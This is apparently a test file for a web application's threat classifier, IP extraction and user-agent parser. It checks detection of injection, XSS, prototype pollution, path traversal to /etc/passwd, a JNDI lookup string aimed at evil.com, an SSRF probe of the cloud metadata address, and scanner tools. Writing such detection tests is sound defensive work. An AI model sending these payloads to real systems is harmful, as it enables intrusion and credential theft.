import { describe, it, expect } from "vitest";
const {
  inspectRequestThreats,
  inspectRawRequestThreats,
  inspectResponseThreats,
} = require("../../utils/threatClassifier");
const { getClientIp } = require("../../utils/clientIp");
const { parseUserAgent } = require("../../utils/userAgentParser");

describe("Threat Classifier & Forensics Utilities", () => {
  describe("getClientIp", () => {
    it("extracts IP from Cloudflare header", () => {
      const req = { headers: { "cf-connecting-ip": "203.0.113.195" } };
      expect(getClientIp(req)).toBe("203.0.113.195");
    });

    it("extracts first IP from X-Forwarded-For header", () => {
      const req = { headers: { "x-forwarded-for": "198.51.100.42, 10.0.0.1" } };
      expect(getClientIp(req)).toBe("198.51.100.42");
    });

    it("normalizes IPv4-mapped IPv6 and ::1 without mangling real IPv6", () => {
      expect(getClientIp({ socket: { remoteAddress: "::ffff:192.168.1.50" } })).toBe("192.168.1.50");
      expect(getClientIp({ socket: { remoteAddress: "::1" } })).toBe("127.0.0.1");
      expect(getClientIp({ socket: { remoteAddress: "2001:db8::1" } })).toBe("2001:db8::1");
    });
  });

  describe("parseUserAgent", () => {
    it("detects scanner bots like sqlmap", () => {
      const parsed = parseUserAgent("sqlmap/1.6.4#stable (https://sqlmap.org)");
      expect(parsed.isBot).toBe(true);
      expect(parsed.isAttackTool).toBe(true);
      expect(parsed.browser).toBe("Sqlmap");
      expect(parsed.device).toBe("bot");
    });

    it("detects mobile Safari on iOS", () => {
      const parsed = parseUserAgent(
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
      );
      expect(parsed.isBot).toBe(false);
      expect(parsed.isAttackTool).toBe(false);
      expect(parsed.device).toBe("mobile");
      expect(parsed.os).toBe("iOS");
      expect(parsed.browser).toBe("Safari");
    });
  });

  describe("inspectRawRequestThreats", () => {
    it("detects honeypot scanner paths", () => {
      const req = { originalUrl: "/.env", query: {} };
      const threat = inspectRawRequestThreats(req);

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("reconnaissance_scan");
      expect(threat.action).toBe("honeypot_path_scan");
    });

    it("detects offensive scanner User-Agent", () => {
      const req = {
        originalUrl: "/api/public/plans",
        headers: { "user-agent": "Mozilla/5.0 Nuclei - Open-source project" },
        query: {},
      };
      const threat = inspectRawRequestThreats(req);

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("reconnaissance_scan");
      expect(threat.severity).toBe("high");
      expect(threat.action).toBe("attack_tool_user_agent");
    });

    it("detects NoSQL injection operators in login body while ignoring plain complex passwords", () => {
      const nosqlReq = {
        originalUrl: "/api/users/login",
        body: { email: "admin@gym.com", password: { $ne: "" } },
        query: {},
        headers: {},
      };
      const nosqlThreat = inspectRawRequestThreats(nosqlReq);
      expect(nosqlThreat).not.toBeNull();
      expect(nosqlThreat.category).toBe("injection_probe");
      expect(nosqlThreat.action).toBe("nosql_injection_detected");

      const safeLoginReq = {
        originalUrl: "/api/users/login",
        body: { email: "admin@gym.com", password: "P@ss'or1=1<script>" },
        query: {},
        headers: {},
      };
      expect(inspectRawRequestThreats(safeLoginReq)).toBeNull();
    });

    it("detects prototype pollution keys", () => {
      const parsed = JSON.parse('{"__proto__":{"isAdmin":true}}');
      const req = {
        originalUrl: "/api/members",
        body: parsed,
        query: {},
        headers: {},
      };
      const threat = inspectRawRequestThreats(req);

      expect(threat).not.toBeNull();
      expect(threat.severity).toBe("critical");
      expect(threat.action).toBe("prototype_pollution_detected");
    });

    it("detects SQL injection, XSS, SSTI/JNDI, SSRF, and path traversal", () => {
      expect(
        inspectRawRequestThreats({
          originalUrl: "/api/members?search=admin'%20OR%201=1%20--",
          query: { search: "admin' OR 1=1 --" },
          headers: {},
        }).action
      ).toBe("sqli_query_detected");

      expect(
        inspectRawRequestThreats({
          originalUrl: "/api/members?name=<script>alert(1)</script>",
          query: { name: "<script>alert(1)</script>" },
          headers: {},
        }).action
      ).toBe("xss_query_detected");

      expect(
        inspectRawRequestThreats({
          originalUrl: "/api/files?path=../../etc/passwd",
          query: { path: "../../etc/passwd" },
          headers: {},
        }).action
      ).toBe("path_traversal_detected");

      expect(
        inspectRawRequestThreats({
          originalUrl: "/api/members",
          query: {},
          headers: { "user-agent": "${jndi:ldap://evil.com/a}" },
        }).action
      ).toBe("cmd_ssti_jndi_detected");

      expect(
        inspectRawRequestThreats({
          originalUrl: "/api/webhooks?url=http://169.254.169.254/latest/meta-data",
          query: { url: "http://169.254.169.254/latest/meta-data" },
          headers: {},
        }).action
      ).toBe("ssrf_probe_detected");
    });
  });

  describe("inspectResponseThreats", () => {
    it("detects unauthorized access to Platform Super Admin API (403)", () => {
      const req = { originalUrl: "/api/platform/users", method: "GET", query: {} };
      const res = { statusCode: 403 };
      const threat = inspectResponseThreats(req, res, { errorCode: "AUTH_FORBIDDEN" });

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("privilege_escalation");
      expect(threat.severity).toBe("critical");
      expect(threat.action).toBe("forbidden_platform_access");
    });

    it("detects CSRF origin denial (403 CSRF_ORIGIN_DENIED)", () => {
      const req = {
        originalUrl: "/api/members",
        method: "POST",
        headers: { origin: "https://evil.example" },
      };
      const res = { statusCode: 403 };
      const threat = inspectResponseThreats(req, res, { errorCode: "CSRF_ORIGIN_DENIED" });

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("csrf_violation");
      expect(threat.severity).toBe("high");
    });

    it("ignores benign SaaS billing/plan gate 403s", () => {
      const req = { originalUrl: "/api/bi/insights", method: "GET" };
      const res = { statusCode: 403 };
      expect(inspectResponseThreats(req, res, { errorCode: "PLAN_LIMIT_REACHED" })).toBeNull();
      expect(inspectResponseThreats(req, res, { errorCode: "TENANT_SUSPENDED" })).toBeNull();
    });

    it("detects cross-tenant IDOR attempts", () => {
      const req = { originalUrl: "/api/members/123", method: "GET" };
      const res = { statusCode: 403 };
      const threat = inspectResponseThreats(req, res, { errorCode: "TENANT_MISMATCH" });

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("idor_attempt");
      expect(threat.action).toBe("cross_tenant_idor_attempt");
    });

    it("detects rate limit trip (429)", () => {
      const req = { originalUrl: "/api/members", method: "GET", query: {} };
      const res = { statusCode: 429 };
      const threat = inspectRequestThreats(req, res);

      expect(threat).not.toBeNull();
      expect(threat.category).toBe("rate_limit_spike");
      expect(threat.severity).toBe("medium");
      expect(threat.action).toBe("rate_limit_exceeded");
    });

    it("returns null for benign standard requests", () => {
      const req = {
        originalUrl: "/api/members?page=1&limit=20",
        query: { page: "1", limit: "20" },
        headers: {},
      };
      const res = { statusCode: 200 };
      expect(inspectRequestThreats(req, res)).toBeNull();
    });
  });
});
